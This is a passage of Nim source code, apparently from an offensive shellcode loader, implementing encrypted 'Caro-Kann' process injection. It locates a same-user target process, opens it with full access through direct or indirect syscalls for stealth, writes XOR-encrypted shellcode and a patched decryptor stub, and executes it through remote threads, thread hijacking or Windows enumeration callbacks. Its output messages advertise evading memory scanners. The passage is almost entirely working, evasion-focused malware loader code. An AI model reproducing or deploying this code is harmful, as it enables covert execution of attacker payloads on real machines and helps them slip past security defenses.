              echo "[*] Waiting for thread pool initialization (5000ms)..."
            Sleep(5000)

        # MODE 2: Inject into existing process (compile-time conditional)
        elif INJECT_PROCESS_NAME != "":
          when defined(VERBOSE):
            echo &"[*] Remote Caro-Kann injection mode: finding process {INJECT_PROCESS_NAME}"
            echo "[*] Using pre-compiled decryptor stub with full evasion"
            echo &"[*]   - Sleep: {CARO_SLEEP_MS}ms delay before decryption"
            echo &"[*]   - Memory: RW (encrypted) → RX (after decrypt)"

          # Get current username
          var currentUser: array[256, char]
          var userSize: DWORD = 256
          if GetUserNameA(cast[LPSTR](addr currentUser), addr userSize) == 0:
            when defined(VERBOSE):
              echo &"[!] GetUserName failed: {GetLastError()}"
            quit(1)

          let currentUsername = ($cast[cstring](addr currentUser)).toLowerAscii()
          when defined(VERBOSE):
            echo &"[*] Current user: {currentUsername}"

          # Enumerate processes using Toolhelp32 (defined at top level)
          let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if hSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var foundPID: DWORD = 0
          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                # Found matching process name, now check if same user
                let hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe32.th32ProcessID)
                if hProc != 0:
                  var hToken: HANDLE
                  if OpenProcessToken(hProc, TOKEN_QUERY, addr hToken) != 0:
                    # Get token user info
                    var userInfo: array[1024, byte]
                    var returnLength: DWORD
                    # TokenUser = 1 (from TOKEN_INFORMATION_CLASS enum)
                    if GetTokenInformation(hToken, cast[TOKEN_INFORMATION_CLASS](1), cast[PVOID](addr userInfo), 1024, addr returnLength) != 0:
                      # Get username from SID
                      var userName: array[256, char]
                      var userNameSize: DWORD = 256
                      var domainName: array[256, char]
                      var domainSize: DWORD = 256
                      var sidType: SID_NAME_USE

                      let pTokenUser = cast[ptr TOKEN_USER](addr userInfo)
                      if LookupAccountSidA(nil, pTokenUser.User.Sid, cast[LPSTR](addr userName), addr userNameSize,
                                          cast[LPSTR](addr domainName), addr domainSize, addr sidType) != 0:
                        let procUsername = ($cast[cstring](addr userName)).toLowerAscii()
                        if procUsername == currentUsername:
                          foundPID = pe32.th32ProcessID
                          when defined(VERBOSE):
                            echo &"[+] Found matching process: {procName} (PID {foundPID}, User: {procUsername})"
                          CloseHandle(hToken)
                          CloseHandle(hProc)
                          break
                    CloseHandle(hToken)
                  CloseHandle(hProc)

              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

          if foundPID == 0:
            when defined(VERBOSE):
              echo &"[!] No matching process found for {INJECT_PROCESS_NAME} with user {currentUsername}"
            quit(1)

          # Open process handle with full access
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # Use NtOpenProcess syscall for stealth
            var clientId: CLIENT_ID
            clientId.UniqueProcess = cast[HANDLE](foundPID)
            clientId.UniqueThread = 0

            var oa: OBJECT_ATTRIBUTES
            oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
            oa.RootDirectory = 0
            oa.ObjectName = nil
            oa.Attributes = 0
            oa.SecurityDescriptor = nil
            oa.SecurityQualityOfService = nil

            let status = NtOpenProcess(addr pi.hProcess, PROCESS_ALL_ACCESS, addr oa, addr clientId)
            if status != 0:
              when defined(VERBOSE):
                echo &"[!] NtOpenProcess failed for PID {foundPID}: {status:#x}"
              quit(1)
          else:
            # Fallback to WinAPI
            pi.hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, foundPID)
            if pi.hProcess == 0:
              when defined(VERBOSE):
                echo &"[!] OpenProcess failed for PID {foundPID}: {GetLastError()}"
              quit(1)

          pi.dwProcessId = foundPID
          when defined(VERBOSE):
            when USE_INDIRECT_SYSCALLS:
              echo &"[+] NtOpenProcess (indirect syscall) success - PID: {foundPID}"
            elif USE_DIRECT_SYSCALLS:
              echo &"[+] NtOpenProcess (direct syscall) success - PID: {foundPID}"
            else:
              echo &"[+] Opened process PID: {foundPID}"

        # STEP 1: Allocate RW memory for ENCRYPTED shellcode
        var payloadAddr: PVOID = nil
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var regionSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)
          let status1 = NtAllocateVirtualMemory(
            pi.hProcess,
            addr payloadAddr,
            0,
            addr regionSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE  # RW only - will be protected to RX by stub
          )
          if status1 != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          payloadAddr = VirtualAllocEx(
            pi.hProcess,
            nil,
            cast[SIZE_T](encryptedShellcode.len),
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE  # RW only - will be protected to RX by stub
          )
          if payloadAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx failed for payload"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo &"[+] Allocated RW memory for encrypted payload at: {cast[int](payloadAddr):#x}"

        # STEP 2: Write ENCRYPTED shellcode to remote process
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var bytesWritten: SIZE_T
          let status2 = NtWriteVirtualMemory(
            pi.hProcess,
            payloadAddr,
            unsafeAddr encryptedShellcode[0],
            cast[SIZE_T](encryptedShellcode.len),
            addr bytesWritten
          )
          if status2 != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory failed: {status2:#x}"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          var bytesWritten: SIZE_T
          if WriteProcessMemory(
            pi.hProcess,
            payloadAddr,
            unsafeAddr encryptedShellcode[0],
            cast[SIZE_T](encryptedShellcode.len),
            addr bytesWritten
          ) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory failed for payload"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo &"[+] Wrote {bytesWritten} bytes of ENCRYPTED payload"

        # STEP 3: Load and patch the pre-compiled decryptor stub
        var decryptorStub = loadCaroKannStub()
        when defined(VERBOSE):
          echo &"[*] Loaded Caro-Kann stub: {decryptorStub.len} bytes"

        # Optional: Create CoE wrapper if --coe-wrapper flag is enabled
        when USE_COE_WRAPPER:
          when defined(VERBOSE):
            echo "[*] CoE wrapper enabled for Caro-Kann - creating wrapper"

          # Build 14-byte CoE wrapper that calls shellcode then loops
          var coeWrapper: array[14, byte] = [
            0x48'u8, 0xB8'u8,                          # mov rax, imm64
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr low 32>
            0x00'u8, 0x00'u8, 0x00'u8, 0x00'u8,        # <shellcode addr high 32>
            0xFF'u8, 0xD0'u8,                          # call rax
            0xEB'u8, 0xFE'u8                           # jmp $ (infinite loop)
          ]

          # Patch wrapper with shellcode address (payloadAddr = encrypted shellcode)
          let shellcodeAddrValue = cast[uint64](payloadAddr)
          copyMem(addr coeWrapper[2], unsafeAddr shellcodeAddrValue, 8)

          # Allocate memory for CoE wrapper in remote process
          var wrapperAddr: PVOID = nil
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var wrapperSize: SIZE_T = cast[SIZE_T](coeWrapper.len)
            let wrapperAllocStatus = NtAllocateVirtualMemory(
              pi.hProcess,
              addr wrapperAddr,
              0,
              addr wrapperSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if wrapperAllocStatus != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory (CoE wrapper) failed: {wrapperAllocStatus:#x}"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)
          else:
            wrapperAddr = VirtualAllocEx(
              pi.hProcess,
              nil,
              cast[SIZE_T](coeWrapper.len),
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if wrapperAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAllocEx (CoE wrapper) failed"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated CoE wrapper at: {cast[uint64](wrapperAddr):#x}"

          # Write CoE wrapper to remote process
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var wrapperBytesWritten: SIZE_T
            let wrapperWriteStatus = NtWriteVirtualMemory(
              pi.hProcess,
              wrapperAddr,
              unsafeAddr coeWrapper[0],
              cast[SIZE_T](coeWrapper.len),
              addr wrapperBytesWritten
            )
            if wrapperWriteStatus != 0:
              when defined(VERBOSE):
                echo &"[!] NtWriteVirtualMemory (CoE wrapper) failed: {wrapperWriteStatus:#x}"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)
          else:
            var wrapperBytesWritten: SIZE_T
            if WriteProcessMemory(
              pi.hProcess,
              wrapperAddr,
              unsafeAddr coeWrapper[0],
              cast[SIZE_T](coeWrapper.len),
              addr wrapperBytesWritten
            ) == 0:
              when defined(VERBOSE):
                echo "[!] WriteProcessMemory (CoE wrapper) failed"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)

          # Change wrapper memory to RX
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            var wrapperProtectSize: SIZE_T = cast[SIZE_T](coeWrapper.len)
            var wrapperOldProtect: ULONG
            var protectWrapperAddr: PVOID = wrapperAddr
            let wrapperProtectStatus = NtProtectVirtualMemory(
              pi.hProcess,
              addr protectWrapperAddr,
              addr wrapperProtectSize,
              PAGE_EXECUTE_READ,
              addr wrapperOldProtect
            )
            if wrapperProtectStatus != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory (CoE wrapper RX) failed: {wrapperProtectStatus:#x}"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)
          else:
            var wrapperOldProtect: DWORD
            if VirtualProtectEx(pi.hProcess, wrapperAddr, cast[SIZE_T](coeWrapper.len), PAGE_EXECUTE_READ, addr wrapperOldProtect) == 0:
              when defined(VERBOSE):
                echo "[!] VirtualProtectEx (CoE wrapper RX) failed"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)

          when defined(VERBOSE):
            echo "[+] CoE wrapper written and protected to RX"

          # Patch Caro-Kann stub: Egg 2 jumps to wrapper (not shellcode directly)
          patchCaroKannStub(decryptorStub, payloadAddr, encryptedShellcode.len, xorKey, wrapperAddr)
        else:
          # Original behavior: Egg 2 jumps directly to shellcode
          patchCaroKannStub(decryptorStub, payloadAddr, encryptedShellcode.len, xorKey)

        # STEP 4: Allocate RW memory for stub in remote process
        var stubAddr: PVOID = nil
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var stubSize: SIZE_T = cast[SIZE_T](decryptorStub.len)
          let status3 = NtAllocateVirtualMemory(
            pi.hProcess,
            addr stubAddr,
            0,
            addr stubSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status3 != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory (stub RW) failed: {status3:#x}"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          stubAddr = VirtualAllocEx(
            pi.hProcess,
            nil,
            cast[SIZE_T](decryptorStub.len),
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[!] VirtualAllocEx (stub RW) failed"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo &"[+] Allocated RW memory for stub at: {cast[int](stubAddr):#x}"

        # STEP 5: Write decryptor stub to remote process
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var stubBytesWritten: SIZE_T
          let status4 = NtWriteVirtualMemory(
            pi.hProcess,
            stubAddr,
            unsafeAddr decryptorStub[0],
            cast[SIZE_T](decryptorStub.len),
            addr stubBytesWritten
          )
          if status4 != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory (stub) failed: {status4:#x}"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          var stubBytesWritten: SIZE_T
          if WriteProcessMemory(
            pi.hProcess,
            stubAddr,
            unsafeAddr decryptorStub[0],
            cast[SIZE_T](decryptorStub.len),
            addr stubBytesWritten
          ) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory (stub) failed"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo &"[+] Wrote {stubBytesWritten} bytes of decryptor stub"

        # STEP 6: Protect stub to RX (clean executable memory)
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var stubProtectSize: SIZE_T = cast[SIZE_T](decryptorStub.len)
          var oldProtect: ULONG
          var protectStubAddr: PVOID = stubAddr
          let status5 = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectStubAddr,
            addr stubProtectSize,
            PAGE_EXECUTE_READ,
            addr oldProtect
          )
          if status5 != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (stub RX) failed: {status5:#x}"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)
        else:
          var oldProtect: DWORD
          if VirtualProtectEx(pi.hProcess, stubAddr, cast[SIZE_T](decryptorStub.len), PAGE_EXECUTE_READ, addr oldProtect) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx (stub RX) failed"
            discard TerminateProcess(pi.hProcess, 1)
            quit(1)

        when defined(VERBOSE):
          echo "[+] Protected stub to RX (clean executable memory)"

        # STEP 7: Execute Caro-Kann stub (via WTH or CreateThread)
        when USE_THREAD_HIJACK:
          # WTH + Caro-Kann: Hijack thread to jump to decryptor stub
          when defined(VERBOSE):
            echo "[*] Using Waiting Thread Hijacking to execute Caro-Kann decryptor"
            echo "[*] Building minimal WTH wrapper..."

          # Build minimal WTH wrapper that jumps to Caro-Kann stub
          # [8 bytes return placeholder][movabs rax, stubAddr; jmp rax]
          var wthWrapper = newSeq[byte](22)

          # Offset 0-7: Placeholder for original return address
          for i in 0..<8:
            wthWrapper[i] = 0x90  # NOP

          # Offset 8-21: JMP to Caro-Kann stub
          wthWrapper[8] = 0x48   # REX.W
          wthWrapper[9] = 0xB8   # MOV RAX, imm64
          let stubAddrValue = cast[uint64](stubAddr)
          wthWrapper[10] = byte((stubAddrValue shr 0) and 0xFF)
          wthWrapper[11] = byte((stubAddrValue shr 8) and 0xFF)
          wthWrapper[12] = byte((stubAddrValue shr 16) and 0xFF)
          wthWrapper[13] = byte((stubAddrValue shr 24) and 0xFF)
          wthWrapper[14] = byte((stubAddrValue shr 32) and 0xFF)
          wthWrapper[15] = byte((stubAddrValue shr 40) and 0xFF)
          wthWrapper[16] = byte((stubAddrValue shr 48) and 0xFF)
          wthWrapper[17] = byte((stubAddrValue shr 56) and 0xFF)
          wthWrapper[18] = 0xFF  # JMP RAX
          wthWrapper[19] = 0xE0
          wthWrapper[20] = 0x90  # NOP
          wthWrapper[21] = 0x90  # NOP

          when defined(VERBOSE):
            echo &"[+] WTH wrapper: {wthWrapper.len} bytes → Caro-Kann stub at {cast[uint64](stubAddr):016X}"

          # Hijack thread to execute our wrapper
          if not executeWTHInjection(pi.dwProcessId, wthWrapper):
            when defined(VERBOSE):
              echo "[!] WTH injection failed for Caro-Kann"
            when SPAWN_PROCESS_PATH != "":
              discard TerminateProcess(pi.hProcess, 1)
            quit(1)

          when defined(VERBOSE):
            echo "[+] Thread hijacked to Caro-Kann decryptor!"
        else:
          # Traditional: Create remote thread pointing to Caro-Kann stub
          var hThread: HANDLE
          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            when defined(VERBOSE):
              when USE_INDIRECT_SYSCALLS:
                echo "[*] Using NtCreateThreadEx (indirect syscall)"
              else:
                echo "[*] Using NtCreateThreadEx (direct syscall)"

            let status6 = NtCreateThreadEx(
              addr hThread,
              0x1FFFFF,  # THREAD_ALL_ACCESS
              nil,
              pi.hProcess,
              stubAddr,  # Point to STUB, not payload!
              nil,
              0,  # CREATE_IMMEDIATELY
              0,
              0,
              0,
              nil
            )
            if status6 != 0:
              when defined(VERBOSE):
                echo &"[!] NtCreateThreadEx failed: {status6:#x}"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)
          else:
            hThread = CreateRemoteThread(
              pi.hProcess,
              nil,
              0,
              cast[LPTHREAD_START_ROUTINE](stubAddr),  # Point to STUB, not payload!
              nil,
              0,
              nil
            )
            if hThread == 0:
              when defined(VERBOSE):
                echo &"[!] CreateRemoteThread failed: {GetLastError()}"
              discard TerminateProcess(pi.hProcess, 1)
              quit(1)

        when defined(VERBOSE):
          when not USE_THREAD_HIJACK:
            echo "[+] Decryptor thread created successfully!"
          echo ""
          echo "    Remote Process Memory Layout:"
          echo &"    ┌─────────────────────────────────────┐"
          echo &"    │ Encrypted Shellcode (RW)            │ → {cast[uint64](payloadAddr):016X}"
          echo &"    │ Size: {encryptedShellcode.len} bytes, XOR key: {xorKey:#x}"
          echo &"    ├─────────────────────────────────────┤"
          echo &"    │ Decryptor Stub (RX)                 │ → {cast[uint64](stubAddr):016X}"
          echo &"    │ Size: {decryptorStub.len} bytes"
          echo &"    └─────────────────────────────────────┘"
          echo ""
          echo "    Execution Timeline:"
          echo &"    [T+0ms]     Thread starts at stub: {cast[uint64](stubAddr):016X}"
          echo &"    [T+{CARO_SLEEP_MS}ms]   Stub wakes, decrypts shellcode (XOR {xorKey:#x})"
          echo &"    [T+{CARO_SLEEP_MS}ms]   Stub protects shellcode to RX"
          echo &"    [T+{CARO_SLEEP_MS}ms]   Stub jumps to shellcode: {cast[uint64](payloadAddr):016X}"
          echo ""

          # Extract process name from path for display
          when SPAWN_PROCESS_PATH != "":
            var processName = SPAWN_PROCESS_PATH
            let lastSlash = processName.rfind('\\')
            if lastSlash != -1:
              processName = processName.substr(lastSlash + 1)
            echo &"[*] Target: {processName} (PID {pi.dwProcessId})"
          else:
            echo &"[*] Target: {INJECT_PROCESS_NAME} (PID {pi.dwProcessId})"

        # Resume the main thread if we spawned the process
        # (Skip if WTH - already resumed earlier for thread pool initialization)
        when SPAWN_PROCESS_PATH != "":
          when not USE_THREAD_HIJACK:
            discard ResumeThread(pi.hThread)

        # Don't wait - let target process continue running
        # The injected shellcode will execute independently
        when defined(VERBOSE):
          # Extract process name again for second message
          when SPAWN_PROCESS_PATH != "":
            var processName2 = SPAWN_PROCESS_PATH
            let lastSlash2 = processName2.rfind('\\')
            if lastSlash2 != -1:
              processName2 = processName2.substr(lastSlash2 + 1)
            echo &"[+] Injection complete - {processName2} remains active with decryptor thread"
          else:
            echo &"[+] Injection complete - {INJECT_PROCESS_NAME} remains active with decryptor thread"

          echo &"[*] Memory scanners will find: RW encrypted data + RX clean stub (no RWX!)"

      else:
        # === LOCAL CARO-KANN ===
        when defined(VERBOSE):
          when USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES:
            echo "[*] Local Caro-Kann + Callback mode"
          else:
            echo "[*] Local self-injection mode"

        # Check if using callbacks
        when USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES:
          # === CARO-KANN + CALLBACKS (use pre-compiled stub) ===
          when defined(VERBOSE):
            echo "[*] Using pre-compiled Caro-Kann decryptor stub"

          # Allocate RW memory for encrypted payload
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr payloadAddr,
              0,
              addr payloadSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)
          else:
            payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for encrypted payload at: {cast[int](payloadAddr):#x}"

          # Write encrypted shellcode
          copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

          # Load Caro-Kann decryptor stub
          let stubData = loadCaroKannStub()
          var patchedStub = stubData

          when defined(VERBOSE):
            echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

          # Patch the stub with shellcode address, size, and XOR key
          # Using the CORRECT egg patterns from working remote Caro-Kann:
          # Egg 1: 0x88 x 6 (shellcode address)
          # Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
          # Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode size)
          # Egg 4: 0x14 0xFF 0x13 0xDE (XOR key)

          when defined(VERBOSE):
            echo &"[*] Patching Caro-Kann stub eggs with shellcode address: {cast[int](payloadAddr):#x}"

          # Find and patch Egg 1: 0x88 x 6
          var eggIndex = 0
          for i in 0..<(patchedStub.len - 5):
            if patchedStub[i] == 0x88 and patchedStub[i+1] == 0x88 and patchedStub[i+2] == 0x88 and
               patchedStub[i+3] == 0x88 and patchedStub[i+4] == 0x88 and patchedStub[i+5] == 0x88:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr payloadAddr, 8)
            when defined(VERBOSE):
              echo "[+] Patched Egg 1 with shellcode address"

          # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 12):
            if patchedStub[i] == 0x49 and patchedStub[i+1] == 0xBA and
               patchedStub[i+2] == 0x00 and patchedStub[i+3] == 0x00 and patchedStub[i+4] == 0x00 and
               patchedStub[i+5] == 0x00 and patchedStub[i+6] == 0x00 and patchedStub[i+7] == 0x00 and
               patchedStub[i+8] == 0x00 and patchedStub[i+9] == 0x00 and
               patchedStub[i+10] == 0x41 and patchedStub[i+11] == 0xFF and patchedStub[i+12] == 0xE2:
              eggIndex = i + 2  # 0x00 bytes start at position +2
              when defined(VERBOSE):
                echo &"[*] Found Egg 2 (jump addr) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr payloadAddr, 8)
            when defined(VERBOSE):
              echo "[+] Patched Egg 2 with jump address"

          # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode length as DWORD)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 3):
            if patchedStub[i] == 0xDE and patchedStub[i+1] == 0xAD and
               patchedStub[i+2] == 0x10 and patchedStub[i+3] == 0xAF:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
              break

          if eggIndex > 0:
            var size32: uint32 = cast[uint32](encryptedShellcode.len)
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr size32, 4)
            when defined(VERBOSE):
              echo &"[+] Patched Egg 3 with shellcode size: {encryptedShellcode.len}"

          # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key as DWORD)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 3):
            if patchedStub[i] == 0x14 and patchedStub[i+1] == 0xFF and
               patchedStub[i+2] == 0x13 and patchedStub[i+3] == 0xDE:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 4 (XOR key) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr xorKey, 4)
            when defined(VERBOSE):
              echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"

          # Allocate RW memory for patched stub
          var stubAddr: PVOID = nil
          var stubSize: SIZE_T = cast[SIZE_T](patchedStub.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status2 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr stubAddr,
              0,
              addr stubSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status2:#x}"
              quit(1)
          else:
            stubAddr = VirtualAlloc(nil, stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if stubAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for stub at: {cast[int](stubAddr):#x}"

          # Write patched stub
          copyMem(stubAddr, unsafeAddr patchedStub[0], patchedStub.len)

          when defined(VERBOSE):
            echo &"[+] Wrote {patchedStub.len} bytes of decryptor stub"

          # Protect stub to RX
          var oldProtectStub: ULONG
          var protectSizeStub: SIZE_T = stubSize
          var protectAddrStub: PVOID = stubAddr

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status3 = NtProtectVirtualMemory(
              cast[HANDLE](-1),
              addr protectAddrStub,
              addr protectSizeStub,
              PAGE_EXECUTE_READ,
              addr oldProtectStub
            )
            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory failed: {status3:#x}"
              quit(1)
          else:
            if VirtualProtect(stubAddr, stubSize, PAGE_EXECUTE_READ, addr oldProtectStub) == 0:
              when defined(VERBOSE):
                echo "[!] VirtualProtect failed"
              quit(1)

          when defined(VERBOSE):
            echo "[+] Protected stub to RX (clean executable memory)"

          # Execute via callback
          when USE_ENUM_MONITORS:
            when defined(VERBOSE):
              echo "[*] Executing Caro-Kann decryptor via EnumDisplayMonitors callback"
            let result = EnumDisplayMonitors(
              cast[HDC](0),
              nil,
              cast[MONITORENUMPROC](stubAddr),
              cast[LPARAM](0)
            )
            when defined(VERBOSE):
              if result != 0:
                echo "[+] EnumDisplayMonitors callback executed"
              else:
                echo "[!] EnumDisplayMonitors returned failure"

          elif USE_ENUM_FONTS:
            when defined(VERBOSE):
              echo "[*] Executing Caro-Kann decryptor via EnumFontFamilies callback"
            let hdc = GetDC(cast[HWND](0))
            if hdc == 0:
              when defined(VERBOSE):
                echo "[!] GetDC failed"
              quit(1)
            let result = EnumFontFamiliesA(
              hdc,
              nil,
              cast[FONTENUMPROC](stubAddr),
              cast[LPARAM](0)
            )
            discard ReleaseDC(cast[HWND](0), hdc)
            when defined(VERBOSE):
              if result != 0:
                echo "[+] EnumFontFamiliesA callback executed"
              else:
                echo "[!] EnumFontFamiliesA returned failure"

          elif USE_ENUM_LOCALES:
            when defined(VERBOSE):
              echo "[*] Executing Caro-Kann decryptor via EnumSystemLocales callback"
            const LCID_INSTALLED: DWORD = 0x00000001
            let result = EnumSystemLocalesA(
              cast[LOCALE_ENUMPROC](stubAddr),
              LCID_INSTALLED
            )
            when defined(VERBOSE):
              if result != 0:
                echo "[+] EnumSystemLocalesA callback executed"
              else:
                echo "[!] EnumSystemLocalesA returned failure"

          when defined(VERBOSE):
            echo "[+] Execution complete"

        else:
          # === TRADITIONAL CARO-KANN (CreateThread with caroKannThreadProc) ===
          # Allocate RW memory for encrypted payload
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr payloadAddr,
              0,
              addr payloadSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)
          else:
            payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for encrypted payload at: {cast[int](payloadAddr):#x}"

          # Write encrypted shellcode
          copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

          # Create context for decryptor thread
          var ctx = CaroKannContext(
            encryptedAddr: payloadAddr,
            size: cast[SIZE_T](encryptedShellcode.len),
            xorKey: xorKey,
            sleepTime: DWORD(CARO_SLEEP_MS)
          )

          when defined(VERBOSE):
            echo "[*] Creating decryptor thread (Caro-Kann stage 2)..."

          # Create thread on decryptor
          let hThread = CreateThread(
            nil,
            0,
            cast[LPTHREAD_START_ROUTINE](caroKannThreadProc),
            cast[PVOID](addr ctx),
            0,
            nil
          )
          if hThread == 0:
            when defined(VERBOSE):
              echo "[!] CreateThread failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] Decryptor thread created successfully"
            echo "[*] Kernel scan will only see: encrypted RW blob + clean decryptor stub"

          # Wait for thread
          discard WaitForSingleObject(hThread, INFINITE)

          when defined(VERBOSE):
            echo "[+] Execution complete"

    elif USE_EARLY_CASCADE:
      # === EARLY CASCADE INJECTION (Shim Engine callback hijack) ===
      when SPAWN_PROCESS_PATH == "":
        {.fatal: "Early Cascade requires --spawn-process".}

